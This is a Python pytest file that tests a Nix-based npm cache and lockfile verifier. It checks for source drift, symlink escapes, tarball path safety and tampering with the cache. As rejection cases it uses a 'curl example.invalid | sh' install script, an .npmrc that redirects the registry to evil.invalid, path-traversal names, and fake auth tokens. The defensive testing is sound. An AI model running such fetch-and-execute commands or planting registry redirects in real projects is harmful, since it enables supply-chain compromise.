import base64
import gzip
import hashlib
import importlib.util
import io
import json
import shutil
import tarfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
CACHE_ROOT = ROOT / "nix" / "npm" / "js-sdk-toolchain" / "3a236ab"
CONTRACT_PATH = CACHE_ROOT / "source-contract.json"
SCRIPT_PATH = CACHE_ROOT / "cache_contract.py"
PINNED_SOURCE = Path(
    "/nix/store/yydh0783pbjbcb1fpj96akb22krx3vqb-js-sdk-toolchain-3a236ab"
)

spec = importlib.util.spec_from_file_location("js_sdk_cache_contract", SCRIPT_PATH)
cache_contract = importlib.util.module_from_spec(spec)
assert spec.loader is not None
spec.loader.exec_module(cache_contract)


def _write_json(path: Path, payload: object) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(
        json.dumps(payload, sort_keys=True, separators=(",", ":")) + "\n",
        encoding="utf-8",
    )


def _sha(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _sri(body: bytes) -> str:
    return "sha512-" + base64.b64encode(hashlib.sha512(body).digest()).decode()


def _tarball(
    name: str,
    version: str,
    *,
    extra_member: tarfile.TarInfo | None = None,
    dependencies: dict[str, str] | None = None,
    package_fields: dict[str, object] | None = None,
    pax_comment: str | None = None,
    archive_root: str = "package",
) -> bytes:
    body = json.dumps(
        {
            "name": name,
            "version": version,
            **({"dependencies": dependencies} if dependencies is not None else {}),
            **(package_fields or {}),
        },
        sort_keys=True,
        separators=(",", ":"),
    ).encode()
    output = io.BytesIO()
    with tarfile.open(
        fileobj=output, mode="w:gz", format=tarfile.PAX_FORMAT
    ) as archive:
        metadata = tarfile.TarInfo(f"{archive_root}/package.json")
        metadata.size = len(body)
        metadata.mode = 0o644
        metadata.mtime = 0
        if pax_comment is not None:
            metadata.pax_headers = {"comment": pax_comment}
        archive.addfile(metadata, io.BytesIO(body))
        if extra_member is not None:
            archive.addfile(extra_member)
    return output.getvalue()


def _fixture(tmp_path: Path):
    source = tmp_path / "source"
    artifacts = tmp_path / "artifacts"
    flows = []
    documents = []
    base_documents = {
        "package.json": '{"name":"fixture-root","version":"0.0.1"}\n',
        "package-lock.json": (
            '{"lockfileVersion":3,"name":"fixture-root",'
            '"packages":{"":{"name":"fixture-root","version":"0.0.1"}},'
            '"version":"0.0.1"}\n'
        ),
    }
    base_documents.update(
        {
            path: f"fixture controller: {path}\n"
            for path in cache_contract.REQUIRED_CONTROLLER_DOCUMENTS
        }
    )
    base_documents["Makefile"] = "all:\n\t@true\n"
    for relative, body in base_documents.items():
        path = source / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding="utf-8")
        documents.append({"path": relative, "sha256": _sha(path)})

    packages = [
        ("shared", "1.0.0"),
        ("shared", "2.0.0"),
        ("@scope/tool", "3.0.0"),
        ("other", "4.0.0"),
        ("last", "5.0.0"),
    ]
    package_bodies = {}
    for index, (flow_id, package_identity) in enumerate(
        zip(cache_contract.EXPECTED_FLOWS, packages, strict=True)
    ):
        flow_path = f"packages/{flow_id}"
        manifest_path = f"{flow_path}/package.json"
        source_lock = f"{flow_path}/package-lock.json" if index < 3 else None
        enriched_lock = f"locks/{flow_id}.package-lock.json"
        manifest = {
            "name": f"@fixture/{flow_id}",
            "version": "0.0.1",
            "dependencies": {package_identity[0]: package_identity[1]},
        }
        _write_json(source / manifest_path, manifest)
        documents.append(
            {"path": manifest_path, "sha256": _sha(source / manifest_path)}
        )
        if source_lock is not None:
            _write_json(
                source / source_lock,
                {
                    "name": manifest["name"],
                    "version": manifest["version"],
                    "lockfileVersion": 3,
                    "packages": {"": manifest},
                },
            )
            documents.append(
                {"path": source_lock, "sha256": _sha(source / source_lock)}
            )
        name, version = package_identity
        body = _tarball(name, version)
        package_bodies[package_identity] = body
        leaf = name.rsplit("/", 1)[-1]
        resolved = f"https://registry.npmjs.org/{name}/-/{leaf}-{version}.tgz"
        _write_json(
            artifacts / enriched_lock,
            {
                "name": manifest["name"],
                "version": manifest["version"],
                "lockfileVersion": 3,
                "requires": True,
                "packages": {
                    "": manifest,
                    f"node_modules/{name}": {
                        "name": name,
                        "version": version,
                        "resolved": resolved,
                        "integrity": _sri(body),
                    },
                },
            },
        )
        flows.append(
            {
                "id": flow_id,
                "path": flow_path,
                "manifest": manifest_path,
                "source_lock": source_lock,
                "enriched_lock": enriched_lock,
            }
        )
    contract_payload = {
        "schema_version": 2,
        "source_revision": "0" * 40,
        "generator": {
            "node_version": "24.19.0",
            "npm_version": "11.17.0",
            "registry_origin": cache_contract.REGISTRY_ORIGIN,
        },
        "documents": sorted(documents, key=lambda row: row["path"]),
        "flows": flows,
    }
    contract_path = tmp_path / "contract.json"
    _write_json(contract_path, contract_payload)
    return (
        cache_contract.load_contract(contract_path),
        source,
        artifacts,
        package_bodies,
    )


def _cache_put(cache: Path, key: str, body: bytes, *, accept=None, integrity=None):
    integrity = integrity or _sri(body)
    algorithm, encoded = integrity.split("-", 1)
    digest = base64.b64decode(encoded).hex()
    content = (
        cache
        / "_cacache"
        / "content-v2"
        / algorithm
        / digest[:2]
        / digest[2:4]
        / digest[4:]
    )
    content.parent.mkdir(parents=True, exist_ok=True)
    content.write_bytes(body)
    metadata = {
        "url": key.removeprefix("make-fetch-happen:request-cache:"),
        "options": {"compress": True},
    }
    if accept is not None:
        metadata["reqHeaders"] = {"accept": accept}
    entry = {
        "key": key,
        "integrity": integrity,
        "time": 0,
        "size": len(body),
        "metadata": metadata,
    }
    raw = json.dumps(entry, sort_keys=True, separators=(",", ":")).encode()
    key_hash = hashlib.sha256(key.encode()).hexdigest()
    index = (
        cache / "_cacache" / "index-v5" / key_hash[:2] / key_hash[2:4] / key_hash[4:]
    )
    index.parent.mkdir(parents=True, exist_ok=True)
    prefix = b"\n" if index.exists() and index.stat().st_size else b""
    with index.open("ab") as handle:
        handle.write(prefix + hashlib.sha1(raw).hexdigest().encode() + b"\t" + raw)
    return index, content


def _rewrite_index(index: Path, mutate) -> None:
    output = []
    for line in index.read_bytes().splitlines():
        _checksum, separator, raw = line.partition(b"\t")
        assert separator
        entry = json.loads(raw)
        mutate(entry)
        changed = json.dumps(entry, sort_keys=True, separators=(",", ":")).encode()
        output.append(hashlib.sha1(changed).hexdigest().encode() + b"\t" + changed)
    index.write_bytes(b"\n".join(output))


def _complete_cache(contract, source, artifacts, bodies, cache):
    inventory = cache_contract.package_inventory(contract, source, artifacts)
    cache.mkdir(parents=True, exist_ok=True)
    (cache / ".fetcher-version").write_bytes(b"2")
    _package, alias_lock = cache_contract._alias_documents(contract, inventory)
    (cache / "package-lock.json").write_bytes(cache_contract._canonical(alias_lock))
    versions = {}
    expected = {}
    for (name, version), package in inventory.items():
        key = f"make-fetch-happen:request-cache:{package['resolved']}"
        _cache_put(cache, key, bodies[(name, version)], integrity=package["integrity"])
        versions.setdefault(name, set()).add(version)
        expected.setdefault(name, {})[version] = package
    packument_indexes = {}
    for name, requested in versions.items():
        body = json.dumps(
            {
                "name": name,
                "versions": {
                    version: {
                        "name": name,
                        "version": version,
                        "dist": {
                            "tarball": expected[name][version]["resolved"],
                            "integrity": expected[name][version]["integrity"],
                        },
                        **{
                            field: value
                            for field, value in expected[name][version].items()
                            if field not in {"name", "version", "resolved", "integrity"}
                            and field not in cache_contract._PACKAGE_LOCK_FLAGS
                        },
                    }
                    for version in sorted(requested)
                },
            },
            sort_keys=True,
            separators=(",", ":"),
        ).encode()
        key = "make-fetch-happen:request-cache:" + cache_contract.packument_url(name)
        index, _ = _cache_put(cache, key, body, accept=cache_contract.CORGI_ACCEPT)
        _cache_put(cache, key, body, accept=cache_contract.FULL_ACCEPT)
        packument_indexes[name] = index
    return inventory, packument_indexes


def _tree_digest(root: Path) -> str:
    digest = hashlib.sha256()
    for path in sorted(root.rglob("*")):
        digest.update(str(path.relative_to(root)).encode() + b"\0")
        if path.is_file():
            digest.update(path.read_bytes())
    return digest.hexdigest()


def test_production_contract_is_exact_and_matches_local_pinned_source():
    contract = cache_contract.load_contract(CONTRACT_PATH)
    assert contract["source_revision"] == "3a236ab909c08dc265a66125c7f118402ab3f3c9"
    assert contract["generator"] == {
        "node_version": "24.20.0",
        "npm_version": "11.19.0",
        "registry_origin": "https://registry.npmjs.org",
    }
    flow_documents = {
        flow[key]
        for flow in contract["flows"]
        for key in ("manifest", "source_lock")
        if flow[key] is not None
    }
    assert {row["path"] for row in contract["documents"]} == {
        *cache_contract.REQUIRED_CONTROLLER_DOCUMENTS,
        "package.json",
        "package-lock.json",
        *flow_documents,
    }
    assert (
        tuple(flow["id"] for flow in contract["flows"])
        == cache_contract.EXPECTED_FLOWS + cache_contract.FIXTURE_FLOWS
    )
    assert [flow["source_lock"] is None for flow in contract["flows"][:5]] == [
        False,
        False,
        False,
        True,
        True,
    ]
    assert [flow["source_lock"] is None for flow in contract["flows"][5:]] == [True] * 10 + [False]
    assert PINNED_SOURCE.is_dir()
    cache_contract.verify_source(contract, PINNED_SOURCE)


def test_source_contract_refuses_drift_and_truly_new_lock(tmp_path):
    contract, source, _artifacts, _bodies = _fixture(tmp_path)
    cache_contract.verify_source(contract, source)
    manifest = source / contract["flows"][0]["manifest"]
    original = manifest.read_bytes()
    manifest.write_text("{}\n", encoding="utf-8")
    with pytest.raises(cache_contract.ContractError, match="source document drift"):
        cache_contract.verify_source(contract, source)
    manifest.write_bytes(original)
    source.joinpath("packages/sdk/package-lock.json").write_text("{}", encoding="utf-8")
    with pytest.raises(cache_contract.ContractError, match="unexpected source lock"):
        cache_contract.verify_source(contract, source)


def test_source_contract_requires_complete_unique_nonoverlapping_coverage(tmp_path):
    contract, _source, _artifacts, _bodies = _fixture(tmp_path)
    payload = json.loads(json.dumps(contract))
    payload["documents"] = [
        row
        for row in payload["documents"]
        if row["path"] != payload["flows"][0]["manifest"]
    ]
    path = tmp_path / "missing.json"
    _write_json(path, payload)
    with pytest.raises(cache_contract.ContractError, match="document coverage"):
        cache_contract.load_contract(path)

    payload = json.loads(json.dumps(contract))
    payload["flows"][1]["path"] = payload["flows"][0]["path"] + "/nested"
    payload["flows"][1]["manifest"] = payload["flows"][1]["path"] + "/package.json"
    path = tmp_path / "overlap.json"
    _write_json(path, payload)
    with pytest.raises(cache_contract.ContractError, match="non-overlapping"):
        cache_contract.load_contract(path)

    payload = json.loads(json.dumps(contract))
    payload["flows"][1]["enriched_lock"] = payload["flows"][0]["enriched_lock"]
    path = tmp_path / "duplicate-lock.json"
    _write_json(path, payload)
    with pytest.raises(cache_contract.ContractError, match="must be unique"):
        cache_contract.load_contract(path)


@pytest.mark.parametrize("fixture_ids", [
    cache_contract.FIXTURE_FLOWS[:-1],
    tuple(reversed(cache_contract.FIXTURE_FLOWS)),
    cache_contract.FIXTURE_FLOWS + ("unexpected",),
])
def test_fixture_inventory_must_be_complete_and_ordered(tmp_path, fixture_ids):
    contract, _source, _artifacts, _bodies = _fixture(tmp_path)
    contract["flows"].extend({"id": name} for name in fixture_ids)
    path = tmp_path / "fixtures.json"
    _write_json(path, contract)
    with pytest.raises(cache_contract.ContractError, match="complete fixture set"):
        cache_contract.load_contract(path)


def test_source_and_artifact_symlinked_parent_components_fail_closed(tmp_path):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    outside = tmp_path / "outside-source"
    shutil.copytree(source / "packages" / "ecs", outside)
    shutil.rmtree(source / "packages" / "ecs")
    (source / "packages" / "ecs").symlink_to(outside, target_is_directory=True)
    with pytest.raises(cache_contract.ContractError, match="unsafe parent"):
        cache_contract.verify_source(contract, source)

    contract, source, artifacts, _bodies = _fixture(tmp_path / "artifact-case")
    outside = tmp_path / "outside-locks"
    shutil.copytree(artifacts / "locks", outside)
    shutil.rmtree(artifacts / "locks")
    (artifacts / "locks").symlink_to(outside, target_is_directory=True)
    with pytest.raises(cache_contract.ContractError, match="unsafe parent"):
        cache_contract.package_inventory(contract, source, artifacts)


@pytest.mark.parametrize(
    "controller",
    [
        ".syncpackrc.json",
        "jest.config.js",
        "test/ecs/setup.ts",
        "scripts/protocol-buffer-generation/index.ts",
        "scripts/rpc-api-generation/index.ts",
        "scripts/utils/shellCommand.ts",
    ],
)
def test_source_contract_binds_every_build_controller(tmp_path, controller):
    contract, source, _artifacts, _bodies = _fixture(tmp_path)
    (source / controller).write_text("hostile controller drift\n", encoding="utf-8")
    with pytest.raises(cache_contract.ContractError, match="source document drift"):
        cache_contract.verify_source(contract, source)


def test_source_contract_rejects_npmrc(tmp_path):
    contract, source, _artifacts, _bodies = _fixture(tmp_path / "npmrc")
    (source / contract["flows"][2]["path"] / "nested").mkdir()
    (source / contract["flows"][2]["path"] / "nested" / ".npmrc").write_text(
        "registry=https://evil.invalid\n", encoding="utf-8"
    )
    with pytest.raises(cache_contract.ContractError, match=r"\.npmrc is forbidden"):
        cache_contract.verify_source(contract, source)


def test_lock_generation_invocation_is_pure_and_runtime_pinned(tmp_path):
    contract, _source, _artifacts, _bodies = _fixture(tmp_path)
    command, environment = cache_contract.lock_generation_invocation(
        contract,
        npm="/nix/store/npm",
        node_version="24.19.0",
        npm_version="11.17.0",
        cache=tmp_path / "cache",
        user_config=tmp_path / "user.npmrc",
        global_config=tmp_path / "global.npmrc",
    )
    assert command[:5] == [
        "/nix/store/npm",
        "install",
        "--package-lock-only",
        "--lockfile-version=3",
        "--ignore-scripts",
    ]
    assert "--registry=https://registry.npmjs.org/" in command
    assert environment["npm_config_registry"] == "https://registry.npmjs.org/"
    with pytest.raises(cache_contract.ContractError, match="runtime identity mismatch"):
        cache_contract.lock_generation_invocation(
            contract,
            npm="/nix/store/npm",
            node_version="24.19.1",
            npm_version="11.17.0",
            cache=tmp_path / "cache",
            user_config=tmp_path / "user.npmrc",
            global_config=tmp_path / "global.npmrc",
        )


def test_alias_project_is_deterministic_and_output_is_new_only(tmp_path):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    first = tmp_path / "first"
    second = tmp_path / "second"
    cache_contract.build_alias_project(contract, source, artifacts, first)
    cache_contract.build_alias_project(contract, source, artifacts, second)
    assert (first / "package.json").read_bytes() == (
        second / "package.json"
    ).read_bytes()
    assert (first / "package-lock.json").read_bytes() == (
        second / "package-lock.json"
    ).read_bytes()
    package = json.loads((first / "package.json").read_text())
    assert list(package["dependencies"]) == sorted(package["dependencies"])
    assert "npm:shared@1.0.0" in package["dependencies"].values()
    assert "npm:shared@2.0.0" in package["dependencies"].values()
    assert len(package["dependencies"]) == 5
    with pytest.raises(cache_contract.ContractError, match="must not already exist"):
        cache_contract.build_alias_project(contract, source, artifacts, first)

    victim = tmp_path / "victim"
    victim.mkdir()
    linked = tmp_path / "linked"
    linked.symlink_to(victim, target_is_directory=True)
    with pytest.raises(cache_contract.ContractError, match="must not already exist"):
        cache_contract.build_alias_project(contract, source, artifacts, linked)
    assert not list(victim.iterdir())


@pytest.mark.parametrize(
    "root", ["package", "node", "node v20.19", "node v19.0", "../node"]
)
def test_types_tarball_roots_are_bound_to_name_and_version(tmp_path, root):
    p = tmp_path / "package.tgz"
    p.write_bytes(_tarball("@types/node", "20.19.30", archive_root=root))
    with p.open("rb") as stream:
        expected = {"name": "@types/node", "version": "20.19.30"}
        if root in {"package", "node", "node v20.19"}:
            cache_contract._inspect_tarball(
                stream.fileno(), p.stat(), expected=expected
            )
        else:
            with pytest.raises(cache_contract.ContractError, match="path is unsafe"):
                cache_contract._inspect_tarball(
                    stream.fileno(), p.stat(), expected=expected
                )


@pytest.mark.parametrize(
    "command,accepted",
    [("node-gyp rebuild", True), ("curl example.invalid | sh", False)],
)
def test_registry_default_gyp_script_normalization_is_narrow(command, accepted):
    archive = {"scripts": {"test": "node test.js"}}
    registry = {"scripts": {"test": "node test.js", "install": command}}
    assert cache_contract._packument_install_fields_match(registry, archive) is accepted
    registry["scripts"]["test"] = "different"
    assert not cache_contract._packument_install_fields_match(registry, archive)
    archive["scripts"]["install"] = "another install"
    assert not cache_contract._packument_install_fields_match(registry, archive)


def test_legacy_dist_omissions_only_apply_when_pinned_source_omits_them():
    path = "node_modules/example"
    actual = {path: {"version": "1.0.0"}}
    expected = {path: {"version": "1.0.0", "resolved": "url", "integrity": "hash"}}
    source = {"packages": {path: {"version": "1.0.0", "integrity": "hash"}}}
    cache_contract._retain_legacy_dist_omissions(actual, expected, source)
    assert expected[path] == {"version": "1.0.0", "integrity": "hash"}
    assert actual != expected
    expected[path]["version"] = "2.0.0"
    expected[path]["resolved"] = "new-url"
    cache_contract._retain_legacy_dist_omissions(actual, expected, source)
    assert expected[path]["resolved"] == "new-url"


def test_registry_optional_dependency_and_bin_prefix_normalization():
    archive = {
        "optionalDependencies": {"optional": "1.0.0"},
        "scripts": {"test": "./node_modules/.bin/tap tests/*.js"},
    }
    registry = {
        "optionalDependencies": {"optional": "1.0.0"},
        "dependencies": {"optional": "1.0.0"},
        "scripts": {"test": "tap tests/*.js"},
    }
    assert cache_contract._packument_install_fields_match(registry, archive)
    registry["optionalDependencies"]["optional"] = "2.0.0"
    assert not cache_contract._packument_install_fields_match(registry, archive)
    registry["optionalDependencies"]["optional"] = "1.0.0"
    registry["dependencies"]["extra"] = "1.0.0"
    assert not cache_contract._packument_install_fields_match(registry, archive)


def test_public_contributor_username_does_not_allow_credential_fields():
    metadata = {"contributors": [{"githubUsername": "public-user"}]}
    cache_contract._json_bytes(json.dumps(metadata).encode(), label="metadata")
    metadata["contributors"][0]["_authToken"] = "secret"
    with pytest.raises(cache_contract.ContractError, match="sensitive field"):
        cache_contract._json_bytes(json.dumps(metadata).encode(), label="metadata")


def test_sensitive_field_check_distinguishes_package_names_from_credentials():
    lock = {
        "packages": {
            "node_modules/cookie": {
                "version": "1.0.0",
                "dependencies": {"token": "1.0.0"},
            }
        }
    }
    cache_contract._json_bytes(json.dumps(lock).encode(), label="lock")
    lock["packages"]["node_modules/cookie"]["_authToken"] = "secret"
    with pytest.raises(cache_contract.ContractError, match="sensitive field"):
        cache_contract._json_bytes(json.dumps(lock).encode(), label="lock")


def test_enriched_root_allows_npm_to_omit_empty_dependencies():
    manifest = {"name": "example", "version": "1.0.0", "dependencies": {}}
    lock = {
        "lockfileVersion": 3,
        "packages": {"": {"name": "example", "version": "1.0.0"}},
    }
    cache_contract._expected_root(manifest, lock, "example")
    lock["packages"][""]["dependencies"] = {"unexpected": "1.0.0"}
    with pytest.raises(cache_contract.ContractError, match="root drift.*dependencies"):
        cache_contract._expected_root(manifest, lock, "example")


@pytest.mark.parametrize("relative", ["../ecs", "../../../../packages/@dcl/ecs"])
@pytest.mark.parametrize("tamper", [None, "version", "link", "unpinned", "extra-link"])
def test_local_lock_targets_are_bound_to_source(tmp_path, tamper, relative):
    contract, source, _artifacts, _bodies = _fixture(tmp_path)
    flow = contract["flows"][1]
    if relative.startswith("../../"):
        flow = {**flow, "path": "test/build-ecs/fixtures/example"}
        old_manifest = contract["flows"][0]["manifest"]
        new_manifest = "packages/@dcl/ecs/package.json"
        (source / new_manifest).parent.mkdir(parents=True)
        shutil.copyfile(source / old_manifest, source / new_manifest)
        for document in contract["documents"]:
            if document["path"] == old_manifest:
                document["path"] = new_manifest
        contract["flows"][0]["manifest"] = new_manifest
    target = json.loads((source / contract["flows"][0]["manifest"]).read_text())
    manifest = {"dependencies": {target["name"]: "file:" + relative}}
    link = f"node_modules/{target['name']}"
    lock = {
        "packages": {relative: dict(target), link: {"resolved": relative, "link": True}}
    }
    if tamper == "version":
        lock["packages"][relative]["version"] = "99.0.0"
    elif tamper == "link":
        lock["packages"][link]["resolved"] = "../../outside"
    elif tamper == "unpinned":
        contract["documents"] = [
            x
            for x in contract["documents"]
            if x["path"] != contract["flows"][0]["manifest"]
        ]
    elif tamper == "extra-link":
        lock["packages"]["node_modules/other"] = {"resolved": "../other", "link": True}
    with cache_contract._directory(source, label="source") as source_fd:
        if tamper is None:
            assert cache_contract._local_lock_targets(
                contract, source_fd, flow, manifest, lock
            ) == {relative}
        else:
            with pytest.raises(cache_contract.ContractError):
                cache_contract._local_lock_targets(
                    contract, source_fd, flow, manifest, lock
                )


@pytest.mark.parametrize("relative", ["../../../../../outside", ".././ecs", "../ecs/../sdk", "/tmp/ecs", "../ecs//src"])
def test_local_dependency_paths_reject_escape_and_noncanonical_forms(relative):
    with pytest.raises(cache_contract.ContractError):
        cache_contract._local_dependency_manifest("test/build-ecs/fixtures/example", relative)


def test_alias_collision_and_enriched_root_drift_fail_closed(tmp_path, monkeypatch):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    monkeypatch.setattr(cache_contract, "alias_for", lambda _name, _version: "same")
    with pytest.raises(cache_contract.ContractError, match="alias collision"):
        cache_contract.build_alias_project(
            contract, source, artifacts, tmp_path / "out"
        )

    lock = artifacts / contract["flows"][0]["enriched_lock"]
    payload = json.loads(lock.read_text())
    payload["packages"][""]["dependencies"] = {"wrong": "9.0.0"}
    _write_json(lock, payload)
    with pytest.raises(cache_contract.ContractError, match="enriched lock root drift"):
        cache_contract.package_inventory(contract, source, artifacts)


def _duplicate_package_records(contract, artifacts):
    records = []
    for flow in contract["flows"][:2]:
        lock_path = artifacts / flow["enriched_lock"]
        lock = json.loads(lock_path.read_text())
        path = next(path for path in lock["packages"] if path)
        records.append((lock_path, lock, path, lock["packages"][path]))
    primary = records[0][3]
    records[1][3].update(
        {
            "name": primary["name"],
            "version": primary["version"],
            "resolved": primary["resolved"],
            "integrity": primary["integrity"],
        }
    )
    return records


def test_duplicate_tarball_can_have_different_dependency_placement(tmp_path):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    records = _duplicate_package_records(contract, artifacts)
    records[0][3]["peer"] = True
    for lock_path, lock, _path, _record in records:
        _write_json(lock_path, lock)
    inventory = cache_contract.package_inventory(contract, source, artifacts)
    assert "peer" not in inventory[("shared", "1.0.0")]
    graphs = [
        cache_contract._normalized_lock_graph(lock, label="test")
        for _, lock, _, _ in records
    ]
    assert graphs[0][records[0][2]]["peer"] is True
    assert "peer" not in graphs[1][records[1][2]]


def test_bin_paths_allow_npm_dot_prefix_normalization_but_reject_drift():
    manifest = {"name": "cli", "version": "1.0.0", "bin": {"cli": "./dist/index.js"}}
    lock = {
        "lockfileVersion": 3,
        "packages": {"": {**manifest, "bin": {"cli": "dist/index.js"}}},
    }
    cache_contract._expected_root(manifest, lock, "cli")
    lock["packages"][""]["bin"]["cli"] = "other.js"
    with pytest.raises(cache_contract.ContractError, match="root drift.*bin"):
        cache_contract._expected_root(manifest, lock, "cli")


def test_duplicate_package_identity_compares_complete_record_order_independently(
    tmp_path,
):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    records = _duplicate_package_records(contract, artifacts)
    graph = {"exact-dependency": "1.2.3"}
    for lock_path, lock, _path, record in records:
        record["dependencies"] = graph
        _write_json(lock_path, lock)
    inventory = cache_contract.package_inventory(contract, source, artifacts)
    assert inventory[("shared", "1.0.0")]["dependencies"] == graph


@pytest.mark.parametrize("graph_record", [0, 1])
def test_duplicate_package_identity_rejects_dependency_drift_in_both_orders(
    tmp_path, graph_record
):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    records = _duplicate_package_records(contract, artifacts)
    for index, (lock_path, lock, _path, record) in enumerate(records):
        record.pop("dependencies", None)
        if index == graph_record:
            record["dependencies"] = {"inconsistent": "9.9.9"}
        _write_json(lock_path, lock)
    with pytest.raises(
        cache_contract.ContractError, match="conflicting package identity"
    ):
        cache_contract.package_inventory(contract, source, artifacts)


@pytest.mark.parametrize(
    ("field", "value", "message"),
    [
        ("version", "../1", "version is malformed"),
        ("name", "../evil", "name is malformed"),
        (
            "resolved",
            "https://registry.npmjs.org/other/-/other-1.0.0.tgz",
            "does not match",
        ),
    ],
)
def test_package_identity_and_tarball_url_are_canonical(
    tmp_path, field, value, message
):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    lock = artifacts / contract["flows"][0]["enriched_lock"]
    payload = json.loads(lock.read_text())
    record = next(value for key, value in payload["packages"].items() if key)
    record[field] = value
    _write_json(lock, payload)
    with pytest.raises(cache_contract.ContractError, match=message):
        cache_contract.package_inventory(contract, source, artifacts)


def test_complete_cache_audits_with_real_tgz_identity(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize(
    ("root_kind", "message"),
    [
        ("source", "source root changed"),
        ("artifacts", "artifact root changed"),
        ("cache", "npm cache root changed"),
    ],
)
def test_cache_audit_holds_each_root_directory_until_verification_finishes(
    tmp_path, monkeypatch, root_kind, message
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    roots = {"source": source, "artifacts": artifacts, "cache": cache}
    root = roots[root_kind]
    moved = tmp_path / f"held-{root_kind}"

    def replace_root() -> None:
        root.rename(moved)
        root.mkdir()

    if root_kind == "cache":
        original = cache_contract._verify_cache_root

        def verify_cache_root(cache_fd, contract_arg, inventory):
            original(cache_fd, contract_arg, inventory)
            replace_root()

        monkeypatch.setattr(cache_contract, "_verify_cache_root", verify_cache_root)
    else:
        original = cache_contract._package_inventory_fds

        def package_inventory_fds(contract_arg, source_fd, artifacts_fd):
            inventory = original(contract_arg, source_fd, artifacts_fd)
            replace_root()
            return inventory

        monkeypatch.setattr(
            cache_contract, "_package_inventory_fds", package_inventory_fds
        )

    with pytest.raises(cache_contract.ContractError, match=message):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_tarball_sri_and_metadata_use_one_fd_and_reject_content_path_swap(
    tmp_path, monkeypatch
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    inventory, _indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    package = next(iter(inventory.values()))
    target = cache_contract._content_path(cache, package["integrity"])
    body = target.read_bytes()
    held = tmp_path / "held-tarball"
    original = cache_contract._inspect_tarball
    observed = []

    def inspect_tarball(fd, before, *, expected):
        if expected["integrity"] == package["integrity"]:
            target.rename(held)
            target.write_bytes(body)
            observed.append((fd, before.st_ino))
        return original(fd, before, expected=expected)

    monkeypatch.setattr(cache_contract, "_inspect_tarball", inspect_tarball)
    with pytest.raises(cache_contract.ContractError, match="content path changed"):
        cache_contract.audit_cache(contract, source, artifacts, cache)
    assert len(observed) == 1


def test_install_verifier_keeps_using_held_cache_after_root_swap(tmp_path, monkeypatch):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    held = tmp_path / "held-cache"
    original = cache_contract._audit_cache_fds
    audit_calls = 0
    install_calls = 0

    def audit_cache_fds(contract_arg, source_fd, artifacts_fd, cache_fd):
        nonlocal audit_calls
        result = original(contract_arg, source_fd, artifacts_fd, cache_fd)
        audit_calls += 1
        if audit_calls == 1:
            cache.rename(held)
            cache.mkdir()
        return result

    def run(_command, *, cwd, env):
        nonlocal install_calls
        install_calls += 1
        flow = next(flow for flow in contract["flows"] if flow["id"] == cwd.name)
        shutil.copyfile(artifacts / flow["enriched_lock"], cwd / "package-lock.json")
        return 0, b""

    monkeypatch.setattr(cache_contract, "_audit_cache_fds", audit_cache_fds)
    monkeypatch.setattr(cache_contract, "_run_install", run)
    with pytest.raises(cache_contract.ContractError, match="npm cache root changed"):
        cache_contract.verify_installs(
            contract, source, artifacts, cache, npm="/nix/store/npm"
        )
    assert install_calls == len(contract["flows"])


def test_cache_index_location_and_directory_types_are_canonical(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _inventory, indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    index = next(iter(indexes.values()))
    misplaced = cache / "_cacache" / "index-v5" / "ff" / "ff" / ("0" * 60)
    misplaced.parent.mkdir(parents=True, exist_ok=True)
    index.rename(misplaced)
    with pytest.raises(
        cache_contract.ContractError, match="misplaced|missing or extra"
    ):
        cache_contract.audit_cache(contract, source, artifacts, cache)

    cache = tmp_path / "symlink-cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    first = next((cache / "_cacache" / "index-v5").iterdir())
    outside = tmp_path / "outside-index"
    first.rename(outside)
    first.symlink_to(outside, target_is_directory=True)
    with pytest.raises(cache_contract.ContractError, match="non-canonical level"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize(
    ("case", "message"),
    [
        ("marker-missing", "root shape"),
        ("marker-wrong", "version 2"),
        ("root-extra", "traversal budget"),
        ("cacache-extra", "traversal budget"),
        ("alias-lock-drift", "alias lock"),
        ("orphan-content", "content tree"),
        ("empty-index-file", "index tree"),
        ("empty-index-directory", "index tree"),
        ("historical-tarball", "exact tarball"),
    ],
)
def test_cache_root_content_and_index_multiplicity_are_exact(tmp_path, case, message):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    inventory, _indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    if case == "marker-missing":
        (cache / ".fetcher-version").unlink()
    elif case == "marker-wrong":
        (cache / ".fetcher-version").write_bytes(b"1")
    elif case == "root-extra":
        (cache / "unexpected").write_bytes(b"not part of the FOD")
    elif case == "cacache-extra":
        (cache / "_cacache" / "tmp").mkdir()
    elif case == "alias-lock-drift":
        (cache / "package-lock.json").write_bytes(b"{}\n")
    elif case == "orphan-content":
        orphan = cache_contract._content_path(cache, _sri(b"orphan"))
        orphan.parent.mkdir(parents=True, exist_ok=True)
        orphan.write_bytes(b"orphan")
    elif case == "empty-index-file":
        empty = cache / "_cacache" / "index-v5" / "aa" / "bb" / ("c" * 60)
        empty.parent.mkdir(parents=True, exist_ok=True)
        empty.write_bytes(b"")
    elif case == "empty-index-directory":
